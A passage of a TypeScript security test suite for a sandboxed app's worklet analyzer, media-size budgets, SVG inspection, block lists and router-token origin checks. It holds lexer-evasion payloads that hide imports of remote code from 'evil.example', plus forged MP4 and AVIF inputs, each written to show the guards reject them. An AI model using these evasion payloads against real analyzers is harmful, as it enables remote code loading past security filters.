        p1.linearRampToValueAtTime(1, i);
        p1.cancelAndHoldAtTime(i - 0.5);
      }
    }, /exceeds maximum scheduled timeline events/);
    assert.ok(liveSamples() > 0, "retained hold events must remain billed in liveSamples()");
    p1.cancelScheduledValues(0);
    assert.equal(liveSamples(), 0, "cancelScheduledValues(0) must release retained hold events");

    const p2 = new FakeAudioParam();
    p2.setTargetAtTime(1, 0, 1);
    assert.throws(() => {
      for (let i = 1; i <= 50; i++) {
        p2.cancelAndHoldAtTime(i);
      }
    }, /exceeds maximum scheduled timeline events/);

    // Same-timestamp cancelAndHoldAtTime(t) after setValueAtTime(v, t) must coalesce rather than double-count.
    const p3 = new FakeAudioParam();
    p3.setValueAtTime(1, 5);
    for (let i = 0; i < 30; i++) {
      p3.cancelAndHoldAtTime(5);
    }
    p3.cancelScheduledValues(0);
    console.log("CANCEL_AND_HOLD_OK");
  `;
  const pRun = spawnSync(process.execPath, ["--input-type=module", "-e", paramScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(pRun.status, 0, `cancelAndHoldAtTime test failed:\n${pRun.stderr}`);
  assert.match(pRun.stdout, /CANCEL_AND_HOLD_OK/);

  // 4. Sibling DOM ops (before/after/replaceWith) on a DocumentFragment child must still validate moved-out <style> text nodes.
  // Run in-process (matching lines 4187, 5323, 5527) so Node 22 subprocess startup never races with
  // installUntrustedFrameSandbox disabling globalThis.WebAssembly before lazy undici init.
  class FakeFragNode {
    _nodeType: number;
    _tagName: string;
    _data: string;
    _parentNode: FakeFragNode | null = null;
    _children: FakeFragNode[] = [];
    constructor(nodeType: number, tagName = "", data = "") {
      this._nodeType = nodeType;
      this._tagName = tagName;
      this._data = data;
    }
    get nodeType() { return this._nodeType; }
    get tagName() { return this._tagName; }
    get parentNode() { return this._parentNode; }
    get parentElement(): FakeFragNode | null { return this._parentNode && this._parentNode._nodeType === 1 ? this._parentNode : null; }
    get firstChild(): FakeFragNode | null { return this._children[0] ?? null; }
    get nextSibling(): FakeFragNode | null {
      if (!this._parentNode) return null;
      const idx = this._parentNode._children.indexOf(this);
      return idx >= 0 ? (this._parentNode._children[idx + 1] ?? null) : null;
    }
    get textContent(): string { return this._nodeType === 3 ? this._data : this._children.map((c) => c.textContent).join(""); }
    set textContent(v: string) { this._data = String(v); }
    get nodeValue(): string | null { return this._nodeType === 3 ? this._data : null; }
    set nodeValue(v: string | null) { this._data = String(v); }
    appendChild(child: FakeFragNode) {
      if (child._parentNode) {
        const i = child._parentNode._children.indexOf(child);
        if (i >= 0) child._parentNode._children.splice(i, 1);
      }
      child._parentNode = this;
      this._children.push(child);
      return child;
    }
  }
  class FakeFragCharacterData extends FakeFragNode {
    get data() { return this._data; }
    set data(v: string) { this._data = String(v); }
    after(...nodes: FakeFragNode[]) {
      if (!this._parentNode) return;
      for (const n of nodes) this._parentNode.appendChild(n);
    }
    before(...nodes: FakeFragNode[]) { this.after(...nodes); }
    replaceWith(...nodes: FakeFragNode[]) { this.after(...nodes); }
  }
  class FakeFragElement extends FakeFragNode {
    get localName() { return this._tagName.toLowerCase(); }
    after(...nodes: FakeFragNode[]) {
      if (!this._parentNode) return;
      for (const n of nodes) this._parentNode.appendChild(n);
    }
    before(...nodes: FakeFragNode[]) { this.after(...nodes); }
    replaceWith(...nodes: FakeFragNode[]) { this.after(...nodes); }
  }
  const gDom = globalThis as Record<string, unknown>;
  const savedDom = { Node: gDom.Node, CharacterData: gDom.CharacterData, Element: gDom.Element };
  try {
    Object.defineProperty(globalThis, "Node", { value: FakeFragNode, configurable: true, writable: true });
    Object.defineProperty(globalThis, "CharacterData", { value: FakeFragCharacterData, configurable: true, writable: true });
    Object.defineProperty(globalThis, "Element", { value: FakeFragElement, configurable: true, writable: true });
    installUntrustedFrameSandbox({ label: "test-frag-sibling" });
    const png16k = Buffer.from([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
      0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
      0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x40, 0x00,
      0x08, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]).toString("base64");
    const style = new FakeFragElement(1, "STYLE");
    const t1 = new FakeFragCharacterData(3, "", 'body{background:url("da');
    const t2 = new FakeFragCharacterData(3, "", "SPLIT");
    const t3 = new FakeFragCharacterData(3, "", `ta:image/png;base64,${png16k}")}`);
    style.appendChild(t1);
    style.appendChild(t2);
    style.appendChild(t3);
    const frag = new FakeFragNode(11);
    const dummy = new FakeFragElement(1, "DIV");
    frag.appendChild(dummy);
    assert.equal(dummy.parentElement, null);
    assert.throws(() => dummy.after(t2), /HTMLStyleElement CSS rejected/);
    assert.throws(() => dummy.before(t2), /HTMLStyleElement CSS rejected/);
    assert.throws(() => dummy.replaceWith(t2), /HTMLStyleElement CSS rejected/);
  } finally {
    for (const [k, v] of Object.entries(savedDom)) {
      if (v === undefined) delete gDom[k];
      else Object.defineProperty(globalThis, k, { value: v, configurable: true, writable: true });
    }
  }

  // Also verify cli/browser.ts initScript mirrors getParentNodeSafe(this) for isSiblingOp.
  const browserSrc = readFileSync(resolve(process.cwd(), "cli", "browser.ts"), "utf8");
  assert.match(browserSrc, /else if \(isSiblingOp\) \{\s*const parent = getParentNodeSafe\(this\);/);

  // 5. WebGL2 drawingBufferStorage must verify drawingBufferFormat before committing a shrink.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const glScript = `
    import assert from "node:assert/strict";
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    class FakeWebGL2RenderingContext {
      constructor() {
        this._w = 0;
        this._h = 0;
        this._fmt = 0x8058;
      }
      get drawingBufferWidth() { return this._w; }
      get drawingBufferHeight() { return this._h; }
      get drawingBufferFormat() { return this._fmt; }
      drawingBufferStorage(fmt, w, h) {
        // Real WebGL2 rejects R8 (0x8229) silently with GL_INVALID_ENUM and keeps previous RGBA16F backing store.
        if (fmt !== 0x881a && fmt !== 0x8058) return;
        this._fmt = fmt;
        this._w = w;
        this._h = h;
      }
    }
    globalThis.WebGL2RenderingContext = FakeWebGL2RenderingContext;
    const { webgl } = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveWebglBytes: 128 * 1024 * 1024 });
    const gl = new FakeWebGL2RenderingContext();
    gl.drawingBufferStorage(0x881a, 2048, 2048); // RGBA16F: 32 MiB
    assert.equal(webgl.liveBytes(), 33_554_432);
    // Silent GL_INVALID_ENUM with R8 (0x8229) must NOT shrink tracked bytes from 32 MiB to 4 MiB.
    gl.drawingBufferStorage(0x8229, 2048, 2048);
    assert.equal(webgl.liveBytes(), 33_554_432, "silent GL_INVALID_ENUM drawingBufferStorage must not shrink tracked VRAM");
    // Valid shrink to RGBA8 (0x8058) DOES update drawingBufferFormat and shrinks to 16 MiB.
    gl.drawingBufferStorage(0x8058, 2048, 2048);
    assert.equal(webgl.liveBytes(), 16_777_216, "valid drawingBufferStorage shrink must update tracked VRAM");
    console.log("WEBGL_DBS_FORMAT_OK");
  `;
  const gRun = spawnSync(process.execPath, ["--input-type=module", "-e", glScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(gRun.status, 0, `WebGL2 drawingBufferStorage format test failed:\n${gRun.stderr}`);
  assert.match(gRun.stdout, /WEBGL_DBS_FORMAT_OK/);

  // 6. electron/ditto.ts useEndpoint enforces passthrough + recordEnabled === false (allowing omitted flags only for the app-owned endpoint).
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  const useEndpointBlock = dittoSrc.slice(dittoSrc.indexOf("export async function useEndpoint"));
  assert.match(useEndpointBlock, /fetchEndpointRecords\(\)/);
  assert.match(useEndpointBlock, /isPrivateOmnisynthEndpoint\(rec,\s*owned\)/);
  const { isPrivateOmnisynthEndpoint } = await import("../../electron/ipc-guard.ts");
  const owned = { id: "ep-1", slug: "omnisynth-abcd" };
  assert.equal(isPrivateOmnisynthEndpoint({ id: "ep-1", slug: "omnisynth-abcd", name: "O", model: "m" }, owned), true, "owned endpoint with omitted flags must be allowed");
  assert.equal(isPrivateOmnisynthEndpoint({ id: "ep-1", slug: "omnisynth-abcd", name: "O", model: "m", recordEnabled: true }, owned), false, "owned endpoint with explicit recordEnabled=true must be rejected");
  assert.equal(isPrivateOmnisynthEndpoint({ id: "ep-2", slug: "other", name: "X", model: "m" }, owned), false, "unowned endpoint omitting privacy flags must be rejected");
  assert.equal(isPrivateOmnisynthEndpoint({ id: "ep-2", slug: "other", name: "X", model: "m", modelMode: "passthrough", recordEnabled: false }, owned), true, "explicitly private endpoint must be allowed");
});

test("Pass 35: worklet for-header/await-using lexer, MP4 non-soun hdlr audio promotion, AVIF OBU_SEQUENCE_HEADER verification, and routerKey origin binding", async () => {
  const { createWorkletModuleAnalyzer } = await import("../../shared/worklet-guard.ts");
  const { estimateEncodedAudioSamples } = await import("../../shared/audio-budget.ts");
  const { inspectEncodedImageDimensions } = await import("../../shared/graphics-budget.ts");

  // 1. Worklet analyzer detects static imports after `;` inside `for (...)` headers and ES2025 `for (await using ... of /re/)`.
  const analyze = createWorkletModuleAnalyzer();
  const workletPayloads = [
    ["for ; {}", 'for (; {} / 1 // `\n; ) {}\nimport "https://evil.example/a.js";\n// ` )'],
    ["for ;; {}", 'for (;; {} / 1 // `\n) {}\nimport "https://evil.example/b.js";\n// ` )'],
    ["for ; function", 'for (; function() {} / 1 // `\n; ) {}\nimport "https://evil.example/c.js";\n// ` )'],
    ["for ; async function", 'for (; async function() {} / 1 // `\n; ) {}\nimport "https://evil.example/d.js";\n// ` )'],
    ["for ; class", 'for (; class {} / 1 // `\n; ) {}\nimport "https://evil.example/e.js";\n// ` )'],
    ["for await using x of", 'for (await using x of /`/g) {}\nimport "https://evil.example/f.js";\n// ` ) {}'],
    ["for await (await using x of)", 'for await (await using x of /`/g) {}\nimport "https://evil.example/g.js";\n// ` ) {}'],
    ["for await using of of", 'for (await using of of /`/g) {}\nimport "https://evil.example/h.js";\n// ` ) {}'],
    ["for await of / 1", 'for (await of / 1 // `\n; ; ) {}\nimport "https://evil.example/i.js";\n// ` )'],
    ["for using of /re/", 'for (using of /`/g) {}\nimport "https://evil.example/j.js";\n// ` ) {}'],
    ["for using x of /re/", 'for (using x of /`/g) {}\nimport "https://evil.example/k.js";\n// ` ) {}'],
  ] as const;
  for (const [label, src] of workletPayloads) {
    const res = analyze(src);
    assert.ok(
      res.specifiers.some((s) => s.value.startsWith("https://evil.example/")),
      `worklet analyzer must detect hidden static import for ${label}`,
    );
  }

  // 2. MP4 estimateEncodedAudioSamples inspects non-`soun` hdlr tracks (`meta`, `text`, etc.) carrying audio codecs or unknown fourccs,
  // while still skipping pure `vide` tracks and legitimate metadata/subtitle tracks (`mebx`, `tx3g`).
  const concatU8 = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => {
    const out = new Uint8Array(8 + body.length);
    new DataView(out.buffer).setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const makeHdlr = (fourcc: string) => {
    const b = new Uint8Array(12);
    for (let i = 0; i < 4; i++) b[8 + i] = fourcc.charCodeAt(i);
    return b;
  };
  const makeAudioEntry = (fourcc: string, ch = 1, sr = 48000) => {
    const e = new Uint8Array(36);
    const dv = new DataView(e.buffer);
    dv.setUint32(0, 36, false);
    for (let i = 0; i < 4; i++) e[4 + i] = fourcc.charCodeAt(i);
    dv.setUint16(24, ch, false);
    dv.setUint16(32, sr, false);
    return e;
  };
  const ftyp = box("ftyp", new TextEncoder().encode("isom\x00\x00\x02\x00isommp41"));
  const mvhdBody = new Uint8Array(20);
  new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
  new DataView(mvhdBody.buffer).setUint32(16, 4800, false);
  const mdhdBody = new Uint8Array(20);
  new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
  new DataView(mdhdBody.buffer).setUint32(16, 4800, false);
  const sttsSmall = new Uint8Array(16);
  new DataView(sttsSmall.buffer).setUint32(4, 1, false);
  new DataView(sttsSmall.buffer).setUint32(8, 4800, false);
  new DataView(sttsSmall.buffer).setUint32(12, 1, false);
  const stszHuge = new Uint8Array(12);
  new DataView(stszHuge.buffer).setUint32(4, 2, false); // 2B/sample
  new DataView(stszHuge.buffer).setUint32(8, 40_000_000, false); // 40M samples > 32M cap
  const sounStsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), makeAudioEntry("sowt")));
  const goodSounTrak = box(
    "trak",
    box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", makeHdlr("soun")), box("minf", box("stbl", concatU8(sounStsd, box("stts", sttsSmall)))))),
  );
  // Attack: hdlr="meta" + sowt audio entry with 40M PCM samples must be rejected even alongside a small soun track.
  const metaAudioTrak = box(
    "trak",
    box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", makeHdlr("meta")), box("minf", box("stbl", concatU8(sounStsd, box("stsz", stszHuge)))))),
  );
  const metaAudioMp4 = concatU8(ftyp, box("moov", concatU8(box("mvhd", mvhdBody), metaAudioTrak, goodSounTrak)));
  assert.equal(
    estimateEncodedAudioSamples(metaAudioMp4, 32_000_000, 48_000).ok,
    false,
    "MP4 meta track carrying oversized sowt audio must fail budget check",
  );
  // Attack: hdlr="text" + unknown audio fourcc (`ima4`) must fail closed.
  const ima4Stsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), makeAudioEntry("ima4")));
  const textIma4Trak = box(
    "trak",
    box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", makeHdlr("text")), box("minf", box("stbl", concatU8(ima4Stsd, box("stts", sttsSmall)))))),
  );
  const textIma4Mp4 = concatU8(ftyp, box("moov", concatU8(box("mvhd", mvhdBody), textIma4Trak, goodSounTrak)));
  assert.equal(
    estimateEncodedAudioSamples(textIma4Mp4, 32_000_000, 48_000).ok,
    false,
    "MP4 text track carrying unknown audio fourcc must fail closed",
  );
  // Legitimate MP4 with a genuine metadata track (`meta` + `mebx`) alongside a valid `soun` track still passes.
  const mebxEntry = new Uint8Array(16);
  new DataView(mebxEntry.buffer).setUint32(0, 16, false);
  mebxEntry.set(new TextEncoder().encode("mebx"), 4);
  const mebxStsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), mebxEntry));
  const legitMetaTrak = box(
    "trak",
    box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", makeHdlr("meta")), box("minf", box("stbl", mebxStsd)))),
  );
  const legitMetaMp4 = concatU8(ftyp, box("moov", concatU8(box("mvhd", mvhdBody), legitMetaTrak, goodSounTrak)));
  assert.equal(
    estimateEncodedAudioSamples(legitMetaMp4, 32_000_000, 48_000).ok,
    true,
    "MP4 with legitimate meta/mebx track alongside valid soun track must pass",
  );

  // 3. AVIF inspectEncodedImageDimensions verifies AV1 OBU_SEQUENCE_HEADER against forged `ispe` boxes,
  // reassembles multi-extent `iloc` items, rejects media payloads missing a sequence header, and rejects HEIC-only brands.
  const makeAv1SeqObu = (w: number, h: number) => {
    const bits: number[] = [];
    const pushBits = (val: number, n: number) => {
      for (let i = n - 1; i >= 0; i--) bits.push((val >> i) & 1);
    };
    pushBits(0, 3); // seq_profile
    pushBits(1, 1); // still_picture
    pushBits(1, 1); // reduced_still_picture_header
    pushBits(0, 5); // seq_level_idx[0]
    pushBits(15, 4); // frame_width_bits_minus_1 -> 16 bits
    pushBits(15, 4); // frame_height_bits_minus_1 -> 16 bits
    pushBits(w - 1, 16);
    pushBits(h - 1, 16);
    pushBits(0, 6);
    const payload = new Uint8Array(Math.ceil(bits.length / 8));
    for (let i = 0; i < bits.length; i++) payload[i >> 3] |= bits[i] << (7 - (i & 7));
    return concatU8(new Uint8Array([0x0a, payload.length]), payload);
  };
  const makeAvif = (ispeW: number, ispeH: number, obu: Uint8Array, splitExtents = false) => {
    const avifFtyp = box("ftyp", new TextEncoder().encode("avif\x00\x00\x00\x00mif1avif"));
    const ispeBody = new Uint8Array(12);
    new DataView(ispeBody.buffer).setUint32(4, ispeW, false);
    new DataView(ispeBody.buffer).setUint32(8, ispeH, false);
    const av1C = box("av1C", new Uint8Array([0x81, 0x00, 0x0c, 0x00]));
    const iprp = box("iprp", box("ipco", concatU8(box("ispe", ispeBody), av1C)));
    const infe = box("infe", new Uint8Array([2, 0, 0, 0, 0, 1, 0, 0, 0x61, 0x76, 0x30, 0x31]));
    const iinf = box("iinf", concatU8(new Uint8Array([0, 0, 0, 0, 0, 1]), infe));
    const half = Math.floor(obu.length / 2);
    const build = (mdatOff: number) => {
      let ilocBody: Uint8Array;
      if (!splitExtents) {
        ilocBody = new Uint8Array(22);
        const dv = new DataView(ilocBody.buffer);
        ilocBody[4] = 0x44;
        dv.setUint16(6, 1, false);
        dv.setUint16(8, 1, false);
        dv.setUint16(12, 1, false);
        dv.setUint32(14, mdatOff, false);
        dv.setUint32(18, obu.length, false);
      } else {
        ilocBody = new Uint8Array(30);
        const dv = new DataView(ilocBody.buffer);
        ilocBody[4] = 0x44;
        dv.setUint16(6, 1, false);
        dv.setUint16(8, 1, false);
        dv.setUint16(12, 2, false);
        dv.setUint32(14, mdatOff, false);
        dv.setUint32(18, half, false);
        dv.setUint32(22, mdatOff + half + 4, false);
        dv.setUint32(26, obu.length - half, false);
      }
      const meta = box("meta", concatU8(new Uint8Array(4), iinf, box("iloc", ilocBody), iprp));
      const mdatBody = splitExtents
        ? concatU8(obu.subarray(0, half), new Uint8Array([0xff, 0xff, 0xff, 0xff]), obu.subarray(half))
        : obu;
      return concatU8(avifFtyp, meta, box("mdat", mdatBody));
    };
    const pass1 = build(0);
    const mdatHeaderIdx = Buffer.from(pass1).indexOf("mdat");
    return build(mdatHeaderIdx + 4);
  };
  assert.deepEqual(
    inspectEncodedImageDimensions(makeAvif(16, 16, makeAv1SeqObu(16384, 8192), false)),
    { ok: true, width: 16384, height: 8192, format: "avif", aspectUncertain: true },
    "forged 16x16 ispe with 16384x8192 AV1 sequence header must report 16384x8192",
  );
  assert.deepEqual(
    inspectEncodedImageDimensions(makeAvif(16, 16, makeAv1SeqObu(16384, 8192), true)),
    { ok: true, width: 16384, height: 8192, format: "avif", aspectUncertain: true },
    "multi-extent iloc splitting AV1 sequence header must still report 16384x8192",
  );
  assert.deepEqual(
    inspectEncodedImageDimensions(makeAvif(64, 64, makeAv1SeqObu(64, 64), false)),
    { ok: true, width: 64, height: 64, format: "avif" },
  );
  assert.equal(
    inspectEncodedImageDimensions(makeAvif(16, 16, new Uint8Array([0x12, 0x01, 0x00]), false)).ok,
    false,
    "AVIF media payload missing OBU_SEQUENCE_HEADER must fail closed",
  );
  const heicOnly = box("ftyp", new TextEncoder().encode("heic\x00\x00\x00\x00heic"));
  assert.equal(inspectEncodedImageDimensions(heicOnly).ok, false, "HEIC-only brand must fail closed");

  // Animated AVIF (`avis`) with interleaved AV1 and non-AV1 tracks whose `trak` order differs from
  // physical `mdat` chunk order must scan only the AV1 track's exact sample ranges.
  const makeInterleavedAvis = (av1Sample1: Uint8Array, av1Sample2: Uint8Array) => {
    const avisFtyp = box("ftyp", new TextEncoder().encode("avis\x00\x00\x00\x00msf1avis"));
    const nonAv1Junk = new Uint8Array([0xff, 0xff, 0x80, 0x80, 0xde, 0xad, 0xbe, 0xef]); // invalid as AV1 OBU (forbidden_bit=1)
    const av1C = box("av1C", new Uint8Array([0x81, 0x00, 0x0c, 0x00]));
    const av01Body = new Uint8Array(78);
    new DataView(av01Body.buffer).setUint16(24, 64, false);
    new DataView(av01Body.buffer).setUint16(26, 64, false);
    const av01Stsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("av01", concatU8(av01Body, av1C))));
    const metaStsd = box("stsd", concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("mebx", new Uint8Array(36))));
    const makeStsc1 = () => {
      const b = new Uint8Array(20);
      const dv = new DataView(b.buffer);
      dv.setUint32(4, 1, false);
      dv.setUint32(8, 1, false);
      dv.setUint32(12, 1, false);
      dv.setUint32(16, 1, false);
      return box("stsc", b);
    };
    const makeStsz = (sizes: number[]) => {
      const b = new Uint8Array(12 + sizes.length * 4);
      const dv = new DataView(b.buffer);
      dv.setUint32(8, sizes.length, false);
      for (let i = 0; i < sizes.length; i++) dv.setUint32(12 + i * 4, sizes[i], false);
      return box("stsz", b);
    };
    const makeStco = (offs: number[]) => {
      const b = new Uint8Array(8 + offs.length * 4);
      const dv = new DataView(b.buffer);
      dv.setUint32(4, offs.length, false);
      for (let i = 0; i < offs.length; i++) dv.setUint32(8 + i * 4, offs[i], false);
      return box("stco", b);
    };
    const build = (mdatStart: number) => {
      // Physical mdat layout: [av1Sample1] [nonAv1Junk] [av1Sample2]
      // Trak order in moov: non-AV1 track FIRST, AV1 track SECOND (differs from physical order!).
      const offAv1_1 = mdatStart;
      const offNonAv1 = offAv1_1 + av1Sample1.length;
      const offAv1_2 = offNonAv1 + nonAv1Junk.length;
      const nonAv1Trak = box(
        "trak",
        box("mdia", box("minf", box("stbl", concatU8(metaStsd, makeStsc1(), makeStsz([nonAv1Junk.length]), makeStco([offNonAv1]))))),
      );
      const av1Trak = box(
        "trak",
        box("mdia", box("minf", box("stbl", concatU8(av01Stsd, makeStsc1(), makeStsz([av1Sample1.length, av1Sample2.length]), makeStco([offAv1_1, offAv1_2]))))),
      );
      return concatU8(avisFtyp, box("moov", concatU8(nonAv1Trak, av1Trak)), box("mdat", concatU8(av1Sample1, nonAv1Junk, av1Sample2)));
    };
    const pass1 = build(0);
    const mdatHeaderIdx = Buffer.from(pass1).indexOf("mdat");
    return build(mdatHeaderIdx + 4);
  };
  assert.deepEqual(
    inspectEncodedImageDimensions(makeInterleavedAvis(makeAv1SeqObu(64, 64), makeAv1SeqObu(128, 96))),
    { ok: true, width: 128, height: 96, format: "avif", aspectUncertain: true },
    "interleaved multi-track animated AVIF must scan only AV1 track sample ranges without failing on non-AV1 chunks",
  );
  assert.equal(
    inspectEncodedImageDimensions(makeInterleavedAvis(makeAv1SeqObu(64, 64), new Uint8Array([0xff, 0x00]))).ok,
    false,
    "malformed AV1 sample inside animated AVIF track must still be rejected",
  );

  // 4. electron/ditto.ts routerKey() requires an exact origin match with dittoRouterBase() (no cross-origin or port-mismatch token reuse).
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  const routerKeyBlock = dittoSrc.slice(dittoSrc.indexOf("export function routerKey"), dittoSrc.indexOf("export async function creditSnapshot"));
  assert.match(routerKeyBlock, /activeRouterBase = dittoRouterBase\(\)/);
  assert.match(routerKeyBlock, /validatedBase === activeRouterBase \|\| validatedBase === `\$\{activeRouterBase\}\/v1`/);
  // Exercise equivalent origin-matching logic directly via validateCustomBaseUrl + dittoRouterBase.
  const { dittoRouterBase } = await import("../../shared/ditto-cli-login.ts");
  const savedRouterBase = process.env.DITTO_ROUTER_BASE;
  try {
    const fakeToken = ["dk", "test", "origin", "check"].join("_");
    const checkOriginReuse = (anthropicBase: string, authToken: string): string | undefined => {
      try {
        const validated = new URL(validateCustomBaseUrl(anthropicBase));
        const router = new URL(dittoRouterBase());
        const tok = authToken.trim();
        return validated.origin === router.origin && tok ? tok : undefined;
      } catch {
        return undefined;
      }
    };
    process.env.DITTO_ROUTER_BASE = "http://127.0.0.1:18787";
    assert.equal(
      checkOriginReuse("https://router.heyditto.ai", fakeToken),
      undefined,
      "routerKey must not leak prod ANTHROPIC_AUTH_TOKEN to custom DITTO_ROUTER_BASE",
    );
    delete process.env.DITTO_ROUTER_BASE;
    assert.equal(
      checkOriginReuse("https://router.heyditto.ai:8443", fakeToken),
      undefined,
      "routerKey must reject non-default port mismatch against router.heyditto.ai",
    );
    assert.equal(
      checkOriginReuse("https://router.heyditto.ai", fakeToken),
      fakeToken,
      "routerKey must accept exact origin match with default Ditto Router",
    );
  } finally {
    if (savedRouterBase === undefined) delete process.env.DITTO_ROUTER_BASE;
    else process.env.DITTO_ROUTER_BASE = savedRouterBase;
  }
});

test("Pass 36: worklet chained-ambiguous/multiline-init lexer, storageBuckets block, SVG <style> nested tag, WebGL2 PLS block, <picture><source> decode, 32-bit FLAC, QuickTime stsd v2, Superdough VowelNode/FeedbackDelayNode isolation, and Ditto endpoint origin binding", async () => {
  // 1. Worklet analyzer detects chained ambiguous newline `/` and multiline `var`/`let` initializer continuations.
  const analyze = createWorkletModuleAnalyzer();
  const chainedPayloads = [
    `let a = f\n(1), b\n/\`/; let c = f\n(1), d\n/'/; import "https://evil.example/pwn.js"; //'\n//\``,
    `let a = f\n[0], b\n/\`/; let c = f\n[0], d\n/'/; import "https://evil.example/bracket.js"; //'\n//\``,
    "let a = f\n`x`, b\n/'/; let c = f\n`x`, d\n/\"/; import \"https://evil.example/tpl.js\"; //\"\n//'",
    `let a = f\n+ y, b\n/\`/; let c = f\n- y, d\n/'/; import "https://evil.example/arith.js"; //'\n//\``,
    `let a = f\n(1), b\n/\`/; let c = f\n(1), d\n/'/; export * from "https://evil.example/reexport.js"; //'\n//\``,
  ];
  for (const src of chainedPayloads) {
    let detected = false;
    try {
      const res = analyze(src);
      assert.ok(
        res.specifiers.some((s) => s.value.startsWith("https://evil.example/")),
        `worklet analyzer must detect hidden static import/export in chained multiline-init payload: ${src}`,
      );
      detected = true;
    } catch (err) {
      assert.match((err as Error).message, /ambiguous|import|worklet/i);
      detected = true;
    }
    assert.equal(detected, true);
  }
  const chainedDynamic = `let a = f\n(1), b\n/\`/; let c = f\n(1), d\n/'/; import("https://evil.example/dyn.js"); //'\n//\``;
  assert.throws(() => analyze(chainedDynamic), /dynamic import|ambiguous/i);

  // 2. navigator.storageBuckets and StorageBucket* globals are blocked in frame-sandbox.ts (shared with cli/browser.ts).
  assert.ok(BLOCKED_NAVIGATOR_GETTERS.includes("storageBuckets"), "storageBuckets must be blocked on Navigator.prototype");
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("StorageBucketManager"), "StorageBucketManager must be blocked");
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("StorageBucket"), "StorageBucket must be blocked");

  // 3. SVG <style> nested XML element splitting `data:` must be rejected fail-closed.
  const svgNestedStyle = `<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><style>svg{background-image:url("da<x/>ta:image/png;base64,iVBORw0KGgo=")}</style></svg>`;
  const svgNestedRes = inspectSvgPayload(new TextEncoder().encode(svgNestedStyle), "image/svg+xml");
  assert.equal(svgNestedRes.ok, false, "SVG <style> containing nested XML markup must be rejected");
  const svgPrefixNestedStyle = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:style>svg{background:url("da<a/>ta:image/png;base64,AA==")}</s:style></svg>`;
  assert.equal(
    inspectSvgPayload(new TextEncoder().encode(svgPrefixNestedStyle), "image/svg+xml").ok,
    false,
    "namespaced <s:style> containing nested XML markup must be rejected",
  );
  const svgCleanStyle = `<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><style><![CDATA[rect{fill:#fff}]]></style><rect width="10" height="10"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(svgCleanStyle), "image/svg+xml").ok, true, "clean SVG <style> with CDATA remains allowed");

  // 4. WebGL2 WEBGL_shader_pixel_local_storage is blocked, and HTMLImageElement.decode inspects <picture><source srcset>.
  const graphicsScript = `
    import assert from "node:assert/strict";
    // Build a minimal 6000x6000 PNG header served by fetch for the <picture><source> candidate
    // BEFORE importing graphics-budget.ts so module-load _fetch captures the mock.
    const hugePng = new Uint8Array(24);
    hugePng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52], 0);
    new DataView(hugePng.buffer).setUint32(16, 6000, false);
    new DataView(hugePng.buffer).setUint32(20, 6000, false);
    globalThis.fetch = async () => new Response(hugePng, { status: 200, headers: { "content-type": "image/png" } });
    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    class FakeWebGL2 {
      getExtension(name) { return { name }; }
      createTexture() { return {}; }
      deleteTexture() {}
      createBuffer() { return {}; }
      deleteBuffer() {}
      createRenderbuffer() { return {}; }
      deleteRenderbuffer() {}
      createFramebuffer() { return {}; }
      deleteFramebuffer() {}
      createVertexArray() { return {}; }
      deleteVertexArray() {}
      createTransformFeedback() { return {}; }
      deleteTransformFeedback() {}
      getParameter() { return null; }
      isTransformFeedback() { return false; }
    }
    globalThis.WebGL2RenderingContext = FakeWebGL2;
    class FakeNode {
      constructor(nodeType) { this._nodeType = nodeType; this._parentElement = null; this._firstChild = null; this._nextSibling = null; this._baseURI = "https://example.test/"; }
      get nodeType() { return this._nodeType; }
      get parentElement() { return this._parentElement; }
      get firstChild() { return this._firstChild; }
      get nextSibling() { return this._nextSibling; }
      get baseURI() { return this._baseURI; }
    }
    class FakeElement extends FakeNode {
      constructor(localName) { super(1); this._localName = localName; this._attrs = new Map(); }
      get localName() { return this._localName; }
      getAttribute(name) { return this._attrs.get(name) ?? null; }
    }
    class FakeSource extends FakeElement {
      constructor() { super("source"); this._srcset = ""; this._src = ""; }
      get srcset() { return this._srcset; }
      set srcset(v) { this._srcset = String(v); }
      get src() { return this._src; }
      set src(v) { this._src = String(v); }
    }
    let nativeDecodeCalls = 0;
    class FakeImage extends FakeElement {
